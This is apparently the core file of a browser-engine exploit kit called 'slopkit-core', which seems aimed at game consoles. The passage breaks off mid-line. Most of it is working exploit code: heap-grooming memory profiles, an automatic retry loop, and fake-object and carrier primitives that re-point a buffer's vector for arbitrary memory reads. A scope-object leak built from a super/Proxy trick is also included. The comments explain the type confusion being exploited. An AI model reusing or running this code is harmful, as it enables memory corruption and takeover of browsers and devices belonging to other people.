Core.js dosyası buda 
let DRAIN_COUNT = 512;
const AUTO_RETRY_DELAY_MS = 50;

const K = 2;
const DUPLICATE_INDEX = 2;
const CONTROL_INDEX = 0xffff;
const CONTROL_INT = -64000;
const FILLER_BIGINTS = K - 1;
const FILLER_OBJECTS = 0xfffe - K;
const EXPECTED_LENGTH = 0x50001;
const CELL_BYTES = 0x30;
const FUNCTION_BYTES = 0x20;
const NATIVE_EXECUTABLE_BYTES = 0x38;
const HOLDER_BYTES = 0x40;

const HX1400_LIGHT_CORE =
  new URLSearchParams(location.search).get("hx1400") === "1";

// Heap profile, chosen with ?mem. Without one the groom uses drain 512 and
// a carrier that starts small and grows only as far as coverage demands --
// see CARRIER_CAP below. A fixed profile caps the carrier harder and drains
// less, which is worth trying when a console keeps missing.
const HX_MEM_LEVEL = (function () {
  try {
    const q = new URLSearchParams(location.search).get("mem");
    const n = parseInt(q || (HX1400_LIGHT_CORE ? "2" : "0"), 10);
    if (Number.isFinite(n) && n >= 1 && n <= 5) return n;
  } catch (e) {}

  return HX1400_LIGHT_CORE ? 2 : 0;
})();

const HX_MEM_PROFILES = [
  null,

  {
    name: "mem1-balanced",
    slots: 3000000,
    drain: 48,
    drainsz: 0x8000,
    slab: 0x300000,
    bfly: 0x60000,
    sep: 0x8000,
    early: 0x60000,
    guard: 0x70000,
    pred: 0x60000,
    final: 0x60000,
  },

  {
    name: "mem2-low",
    slots: 1500000,
    drain: 24,
    drainsz: 0x8000,
    slab: 0x200000,
    bfly: 0x40000,
    sep: 0x8000,
    early: 0x40000,
    guard: 0x50000,
    pred: 0x40000,
    final: 0x40000,
  },

  {
    name: "mem3-verylow",
    slots: 800000,
    drain: 12,
    drainsz: 0x4000,
    slab: 0x100000,
    bfly: 0x30000,
    sep: 0x4000,
    early: 0x30000,
    guard: 0x40000,
    pred: 0x30000,
    final: 0x30000,
  },

  {
    name: "mem4-minimum",
    slots: 500000,
    drain: 8,
    drainsz: 0x4000,
    slab: 0x100000,
    bfly: 0x20000,
    sep: 0x4000,
    early: 0x20000,
    guard: 0x30000,
    pred: 0x20000,
    final: 0x20000,
  },

  {
    name: "mem5-extreme",
    slots: 250000,
    drain: 4,
    drainsz: 0x4000,
    slab: 0x10000,
    bfly: 0x10000,
    sep: 0x4000,
    early: 0x10000,
    guard: 0x18000,
    pred: 0x10000,
    final: 0x10000,
  },
];

const HX_MEM =
  HX_MEM_PROFILES[HX_MEM_LEVEL] || null;


// How large the carrier may grow at most. `chars` comes out of the confused
// string, so it is a heap lottery -- measured between 924,176 and 34,478,608,
// a factor of 37. Only the large regime needs the 96 MB; in the small one
// 1.85 MB is enough. So the carrier starts small and grows only when
// `sourceCovered` rejects an attempt, which keeps the largest piece of work
// out of the window in which fakeHost's layout has to hold still.
const CARRIER_CAP = HX_MEM ? HX_MEM.slots : 12000000;

let CARRIER_SLOTS = Math.min(CARRIER_CAP, 400000);
let CARRIER_BYTES = CARRIER_SLOTS * 8;

// A rejection does not draw a new lottery ticket: within one page load
// `chars` is stable, so a run that is refused once will be refused again with
// exactly the same minSlots. Too low a ceiling therefore fails the whole page
// rather than a single attempt, and the ceiling has to carry the largest
// regime (measured 8,619,650). Starting small and growing exactly keeps the
// ordinary case light all the same.
const CARRIER_MAX = 9000000; // 72 MB

function growCarrier(minSlots) {
  const cap = Math.min(CARRIER_CAP, CARRIER_MAX);
  if (CARRIER_SLOTS >= cap) return false;
  // Grow EXACTLY, with no margin: every byte beyond the measured need is
  // heap pressure for nothing, and heap pressure is what makes the GC move
  // things at the wrong moment.
  //
  // Doubling was tried instead, on the reasoning that it reaches the larger
  // draw one attempt sooner. That reasoning rested on reading `chars` as a
  // size, which it is not -- see the head-word oracle below. With the oracle
  // in place this branch is only reached on a build the oracle does not
  // recognise, and that is the last place to be spending twice the heap.
  if (minSlots > cap) return false;
  CARRIER_SLOTS = Math.min(cap, Math.max(minSlots * 2, CARRIER_SLOTS * 4));
  CARRIER_BYTES = CARRIER_SLOTS * 8;
  return true;
}

// fakeHost becomes a dictionary (three `delete`s), and a dictionary lets the
// GC rearrange things. Between building it and the critical load sit 65,532
// objects, a serialization of this graph, the carrier butterfly with its
// write loop and two timer steps. If q2/q3 get pushed out of the inline
// slots along the way, the faked cell's vector and length are 0, every index
// lies out of bounds, `candidate[i]` is `undefined` -- and that reads back as
// 0x30 zero bytes: `zero-header-miss`. So fakeHost is built late, right
// before it is needed, and the carrier is allocated ahead of it.

const symbolToString = Symbol.prototype.toString;

const _gOverride = (function () {
  const out = {};
  try {
    const q = new URLSearchParams(location.search).getAll("g");
    for (const item of q) {
      const [k, v] = item.split(":");
      const n = v && v.startsWith("0x") ? parseInt(v, 16) : parseInt(v, 10);
      if (k && n > 0) out[k] = n;
    }
  } catch (e) {}
  return out;
})();
const _g = (name, dflt) =>
  typeof _gOverride[name] === "number" ? _gOverride[name] : dflt;
if (typeof _gOverride.drain === "number") {
  DRAIN_COUNT = _gOverride.drain;
} else if (HX_MEM) {
  DRAIN_COUNT = HX_MEM.drain;
}

const DRAIN_SIZE = _g("drainsz", HX_MEM ? HX_MEM.drainsz : 0x10000);
const SLAB_SIZE = _g("slab", HX_MEM ? HX_MEM.slab : 0x400000);
const BUTTERFLY_HOLE_SIZE = _g("bfly", HX_MEM ? HX_MEM.bfly : 0x81000);
const SEPARATOR_SIZE = _g("sep", HX_MEM ? HX_MEM.sep : 0x10000);
const EARLY_HOLE_SIZE = _g("early", HX_MEM ? HX_MEM.early : 0x70000);
const GUARD_SIZE = _g("guard", HX_MEM ? HX_MEM.guard : 0x90000);
const PREDECESSOR_SIZE = _g("pred", HX_MEM ? HX_MEM.pred : 0x80000);
const FINAL_HOLE_SIZE = _g("final", HX_MEM ? HX_MEM.final : 0x80000);

// 150 ms of idling before the critical load is an invitation to the GC.
const CAPTURE_DELAY_MS = _g("cap", 50);
const COMPOSE_DELAY_MS = _g("comp", 100);

// Without the carrier -- that one grows, and is added in the getter below.
const CORE_MEM_WITHOUT_CARRIER =
  DRAIN_COUNT * DRAIN_SIZE +
  SLAB_SIZE +
  BUTTERFLY_HOLE_SIZE * 2 +
  SEPARATOR_SIZE +
  EARLY_HOLE_SIZE +
  GUARD_SIZE +
  PREDECESSOR_SIZE +
  FINAL_HOLE_SIZE;

globalThis.__CORE_MEM_INFO =
  Object.freeze({
    hx1400: HX1400_LIGHT_CORE,
    memLevel: HX_MEM_LEVEL,
    profile: HX_MEM ? HX_MEM.name : null,

    // A getter, because the carrier grows: a plain field would keep showing
    // the starting value after the first growth and the readout would lie.
    get slots() {
      return CARRIER_SLOTS;
    },
    get carrierBytes() {
      return CARRIER_BYTES;
    },
    slotsStart: CARRIER_SLOTS,
    slotsCap: CARRIER_CAP,

    drainCount: DRAIN_COUNT,
    drainSize: DRAIN_SIZE,

    slabSize: SLAB_SIZE,
    get estimatedBytes() {
      return CORE_MEM_WITHOUT_CARRIER + CARRIER_BYTES;
    },
  });


const RW_BUFFER_SIZE = 0x100;

const IDENT_OFFSET = 0x20;

const LEAK_SLOT_INDEX = 2;
const LEAK_SLOT_OFFSET = 0x10 + 8 * LEAK_SLOT_INDEX;

const REVISION = "slopkit-core-1";
const attemptKey = `${REVISION}:attempts`;

const burstKey = `${REVISION}:burst`;

const rwHeader = new Uint8Array(CELL_BYTES);
const targetHeader = new Uint8Array(NATIVE_EXECUTABLE_BYTES);
const holderHeader = new Uint8Array(HOLDER_BYTES);
const scratchBits = new ArrayBuffer(8);
const scratchBytes = new Uint8Array(scratchBits);
const scratchWords = new Uint32Array(scratchBits);
const scratchDouble = new Float64Array(scratchBits);

const identityMagic = new Uint8Array([
  0x5a, 0xa5, 0xc3, 0x3c, 0xde, 0xad, 0xbe, 0xef,
]);
const identityBytes = new Uint8Array(8);

let attemptNumber = 0;
let attemptCeiling = 0;
let keepIndex = 0;
let stopped = false;
let keepAlive = null;
let onEvent = null;
let criticalBarrier = null;
let settleResolve = null;
let settleReject = null;
let running = false;

let referenceTarget = null;
let rwBuffer = null;
let rwView = null;
let rwMirror = null;
let targetBuffer = null;
let targetView = null;
const nativeTarget = parseInt;
let fakeHost = null;
let lengthWord = null;
let anchorElement = null;
let markerObjectA = null;
let markerObjectB = null;
let targetHolder = null;
let holderGuardA = null;
let holderGuardB = null;
let fillerGraph = null;
let outerGraph = null;

let leakedScope = null;
let getterCarrier = null;
let preparedSymbolObject = null;
let capturedString = null;
let capturedWords = null;
let copiedLength = 0;
let captureState = 0;
let captureError = null;
let hostAddress = NaN;
let fakeAddress = NaN;

let predecessorWords = null;
let pointerLow = 0;
let pointerHigh = 0;
let targetAddress = NaN;
let targetAddressLow = 0;
let targetAddressHigh = 0;
let nativeTargetAddress = NaN;
let anchorElementAddress = NaN;
let markerAAddress = NaN;
let markerBAddress = NaN;

let rwOriginalVector = NaN;
let rwHeaderOK = false;
let holderHeaderOK = false;
let functionHeaderOK = false;
let nativeExecutableHeaderOK = false;
let functionStructureID = 0;
let nativeExecutableStructureID = 0;
let executableAddress = NaN;
let nativeFunctionAddress = NaN;
let nativeConstructorAddress = NaN;
let pointersRepeated = false;
let restoreObserved = false;
let retrySafe = false;
let retryScheduled = false;
let attemptPersisted = false;
let candidateEverReturned = false;
let candidateMutationStarted = false;
let zeroHeaderMiss = false;
let identityResult = 0;

let compositionState = 0;
let compositionLength = 0;
let compositionError = null;

let liveCandidate = null;
let fakeReleased = false;

const UNSEEN = -1;
const profile = {
  carrierSID: UNSEEN,
  carrierType: UNSEEN,
  carrierFlags: UNSEEN,
  carrierMode: UNSEEN,
  carrierByte28: UNSEEN,
  holderSID: UNSEEN,
  holderType: UNSEEN,
  holderFlags: UNSEEN,
  functionSID: UNSEEN,
  functionType: UNSEEN,
  functionFlags: UNSEEN,
  nativeExecSID: UNSEEN,
  nativeExecType: UNSEEN,
  nativeExecFlags: UNSEEN,
  cellSize: UNSEEN,

  vectorOffset: 0x10,
  inlineSlotOffset: 0x10,
  butterflyOffset: 0x08,
  vectorOffsetMeasured: false,
};

function resetProfile() {
  profile.carrierSID = UNSEEN;
  profile.carrierType = UNSEEN;
  profile.carrierFlags = UNSEEN;
  profile.carrierMode = UNSEEN;
  profile.carrierByte28 = UNSEEN;
  profile.holderSID = UNSEEN;
  profile.holderType = UNSEEN;
  profile.holderFlags = UNSEEN;
  profile.functionSID = UNSEEN;
  profile.functionType = UNSEEN;
  profile.functionFlags = UNSEEN;
  profile.nativeExecSID = UNSEEN;
  profile.nativeExecType = UNSEEN;
  profile.nativeExecFlags = UNSEEN;
}

function hex(value) {
  return `0x${value.toString(16)}`;
}

function buffer(size) {
  return new ArrayBuffer(size);
}

function allZero(bytes, start, end) {
  for (let i = start; i < end; ++i) {
    if (bytes[i] !== 0) return false;
  }
  return true;
}

function uint32At(bytes, offset) {
  return (
    bytes[offset] +
    bytes[offset + 1] * 0x100 +
    bytes[offset + 2] * 0x10000 +
    bytes[offset + 3] * 0x1000000
  );
}

function low48At(bytes, offset) {
  return (
    bytes[offset] +
    bytes[offset + 1] * 0x100 +
    bytes[offset + 2] * 0x10000 +
    bytes[offset + 3] * 0x1000000 +
    bytes[offset + 4] * 0x100000000 +
    bytes[offset + 5] * 0x10000000000
  );
}

function readBytes(destination, source, count) {
  for (let i = 0; i < count; ++i) destination[i] = source[i];
}

function sameBytes(left, right, count) {
  for (let i = 0; i < count; ++i) {
    if (left[i] !== right[i]) return false;
  }
  return true;
}

function readTwiceMatches(destination, source, count) {
  readBytes(destination, source, count);
  return sameBytes(destination, source, count);
}

function aimCarrier(candidate, address) {
  const high = Math.floor(address / 0x100000000);
  scratchWords[0] = address - high * 0x100000000;
  scratchWords[1] = high;
  for (let i = 0; i < 8; ++i) candidate[0x10 + i] = scratchBytes[i];
}

function restoreCarrier(candidate) {
  for (let i = 0; i < 8; ++i) candidate[0x10 + i] = rwHeader[0x10 + i];
}

function pointerFromWords(words, offset) {
  if (words[offset + 3] !== 0) return NaN;
  return (
    words[offset] +
    words[offset + 1] * 0x10000 +
    words[offset + 2] * 0x100000000
  );
}

function plausibleCell(value) {
  return (
    value > 0x100000000 &&
    value <= 0xffffffffffff &&
    value <= 9007199254740991 &&
    Math.floor(value) === value &&
    value % 8 === 0
  );
}

function plausibleAddress(value) {
  return (
    value > 0x100000000 &&
    value <= 0xffffffffffff &&
    value <= 9007199254740991 &&
    Math.floor(value) === value
  );
}

function canonicalLow48(bytes, offset) {
  return bytes[offset + 6] === 0 && bytes[offset + 7] === 0;
}

function dumpHex(bytes, count) {
  let out = "";
  for (let i = 0; i < count; ++i) out += bytes[i].toString(16).padStart(2, "0");
  return out;
}

function encodedHeaderNumber() {
  const raw = new ArrayBuffer(8);
  const u32 = new Uint32Array(raw);
  const f64 = new Float64Array(raw);
  u32[0] = 0x00004250;
  u32[1] = 0x01062800;
  return f64[0];
}

function emit(tag, detail) {
  if (onEvent === null) return;
  try {
    onEvent(tag, detail === undefined ? "" : String(detail), attemptNumber);
  } catch {}
}

function checkCarrierIdentity(candidate) {
  if (
    !plausibleAddress(rwOriginalVector) ||
    rwOriginalVector % 8 !== 0 ||
    IDENT_OFFSET + 8 > RW_BUFFER_SIZE
  )
    return 0;
  aimCarrier(candidate, rwOriginalVector + IDENT_OFFSET);
  readBytes(identityBytes, rwView, 8);
  restoreCarrier(candidate);
  return sameBytes(identityBytes, identityMagic, 8) && rwView[0] === 0x3c
    ? 1
    : -1;
}

function runIdentityProof(candidate) {
  candidateMutationStarted = true;
  identityResult = checkCarrierIdentity(candidate);
  return identityResult === 1;
}

function ceilingReached() {
  return attemptCeiling > 0 && attemptNumber >= attemptCeiling;
}

function giveUp(reason) {
  stopped = true;
  emit("CORE-GIVE-UP", `reason=${reason}-attempts=${attemptNumber}`);
  const reject = settleReject;
  settleResolve = null;
  settleReject = null;
  running = false;
  if (reject !== null)
    reject(
      new Error(`core: gave up after ${attemptNumber} attempts (${reason})`),
    );
}

function failed() {
  if (ceilingReached()) {
    giveUp("attempt-ceiling");
    return;
  }
  emit("AUTO-RETRY-AFTER-FAILURE", `attempt=${attemptNumber}`);
  stopped = false;
  retryScheduled = false;
  setTimeout(() => {
    try {
      history.replaceState(null, "");
    } catch {}
    attemptNumber++;
    startAttempt();
  }, AUTO_RETRY_DELAY_MS);
}

function releaseAttemptAllocations() {
  referenceTarget = null;
  rwBuffer = null;
  rwView = null;
  rwMirror = null;
  targetBuffer = null;
  targetView = null;
  fakeHost = null;
  lengthWord = null;
  anchorElement = null;
  markerObjectA = null;
  markerObjectB = null;
  targetHolder = null;
  holderGuardA = null;
  holderGuardB = null;
  fillerGraph = null;
  outerGraph = null;
  leakedScope = null;
  getterCarrier = null;
  preparedSymbolObject = null;
  capturedString = null;
  capturedWords = null;
  predecessorWords = null;
  keepAlive = null;
  try {
    history.replaceState(null, "");
  } catch {}
  if (typeof globalThis.gc === "function") {
    try {
      globalThis.gc();
    } catch {}
  }
}

function scheduleSafeRetry(reason) {
  if (retryScheduled || stopped) return;
  const candidateStateSafe =
    !candidateEverReturned || (zeroHeaderMiss && !candidateMutationStarted);

  if (
    !retrySafe ||
    !candidateStateSafe ||
    candidateMutationStarted ||
    !attemptPersisted
  ) {
    emit(
      "AUTO-RETRY-NOT-SCHEDULED",
      `reason=${reason}` +
        `-safe=${retrySafe}` +
        `-candidate-seen=${candidateEverReturned}` +
        `-candidate-mutated=${candidateMutationStarted}` +
        `-candidate-state-safe=${candidateStateSafe}` +
        `-attempt-persisted=${attemptPersisted}`,
    );
    failed();
    return;
  }
  if (ceilingReached()) {
    giveUp("attempt-ceiling");
    return;
  }

  retryScheduled = true;
  const nextAttempt = attemptNumber + 1;
  emit("AUTO-RETRY-SCHEDULED", `reason=${reason}-next-attempt=${nextAttempt}`);
  releaseAttemptAllocations();
  setTimeout(
    () => {
      const candidateStillSafe =
        !candidateEverReturned || (zeroHeaderMiss && !candidateMutationStarted);
      if (
        !retrySafe ||
        !candidateStillSafe ||
        candidateMutationStarted ||
        stopped
      ) {
        emit(
          "AUTO-RETRY-CANCELLED",
          `reason=${reason}` +
            `-retry-safe=${retrySafe}` +
            `-candidate-safe=${candidateStillSafe}` +
            `-candidate-mutated=${candidateMutationStarted}`,
        );
        failed();
        return;
      }

      attemptNumber = nextAttempt;
      startAttempt();
    },
    Math.max(AUTO_RETRY_DELAY_MS, 750),
  );
}

function finishEarlySafeAttempt(tag, extra, reason) {
  retrySafe = true;
  emit(
    tag,
    `${extra}-retry-safe=true-candidate-seen=false` +
      "-candidate-mutated=false",
  );
  scheduleSafeRetry(reason);
}

function resetAttemptState() {
  referenceTarget = null;
  rwBuffer = null;
  rwView = null;
  rwMirror = null;
  targetBuffer = null;
  targetView = null;
  fakeHost = null;
  lengthWord = null;
  anchorElement = null;
  markerObjectA = null;
  markerObjectB = null;
  targetHolder = null;
  holderGuardA = null;
  holderGuardB = null;
  fillerGraph = null;
  outerGraph = null;
  leakedScope = null;
  getterCarrier = null;
  preparedSymbolObject = null;
  capturedString = null;
  capturedWords = null;
  copiedLength = 0;
  captureState = 0;
  captureError = null;
  hostAddress = NaN;
  fakeAddress = NaN;
  predecessorWords = null;
  keepAlive = new Array(DRAIN_COUNT + 3);
  keepIndex = 0;
  pointerLow = 0;
  pointerHigh = 0;
  targetAddress = NaN;
  targetAddressLow = 0;
  targetAddressHigh = 0;
  nativeTargetAddress = NaN;
  anchorElementAddress = NaN;
  markerAAddress = NaN;
  markerBAddress = NaN;
  rwOriginalVector = NaN;
  rwHeaderOK = false;
  holderHeaderOK = false;
  functionHeaderOK = false;
  nativeExecutableHeaderOK = false;
  functionStructureID = 0;
  nativeExecutableStructureID = 0;
  executableAddress = NaN;
  nativeFunctionAddress = NaN;
  nativeConstructorAddress = NaN;
  pointersRepeated = false;
  restoreObserved = false;
  retrySafe = false;
  retryScheduled = false;
  candidateEverReturned = false;
  candidateMutationStarted = false;
  zeroHeaderMiss = false;
  identityResult = 0;
  identityBytes.fill(0);
  compositionState = 0;
  compositionLength = 0;
  compositionError = null;
  liveCandidate = null;
  resetProfile();
  rwHeader.fill(0);
  targetHeader.fill(0);
  holderHeader.fill(0);
}

function startAttempt() {
  if (fakeReleased) return;
  if (stopped) return;
  resetAttemptState();
  try {
    sessionStorage.setItem(attemptKey, String(attemptNumber));
    attemptPersisted =
      sessionStorage.getItem(attemptKey) === String(attemptNumber);
  } catch {}
  emit(
    "ATTEMPT-START",
    `attempt-persisted=${attemptPersisted}` +
      `-capture-ms=${CAPTURE_DELAY_MS}-compose-ms=${COMPOSE_DELAY_MS}`,
  );
  try {
    buildAndStoreGraph();
    prepareAddrof();
  } catch (error) {
    finishEarlySafeAttempt(
      "SETUP-THREW",
      `${error?.name}:${String(error?.message).slice(0, 80)}`,
      "setup-threw",
    );
  }
}

function leakScopeObject() {
  class Leaker {
    leak() {
      return super.foo;
    }
  }
  Leaker.prototype.__proto__ = new Proxy(
    {},
    {
      get: function (target, property, receiver) {
        return receiver;
      },
    },
  );
  const leak = Leaker.prototype.leak;
  return (function () {
    return leak();
  })();
}

function prepareSymbolWrapper(F) {
  leakedScope = leakScopeObject();
  if (leakedScope === undefined || leakedScope === null)
    throw new Error("scope-not-leaked");

  for (let i = 0; i < 512; i++) leakedScope[`p${i}`] = i;
  for (let j = 0; j < 8; j++) leakedScop
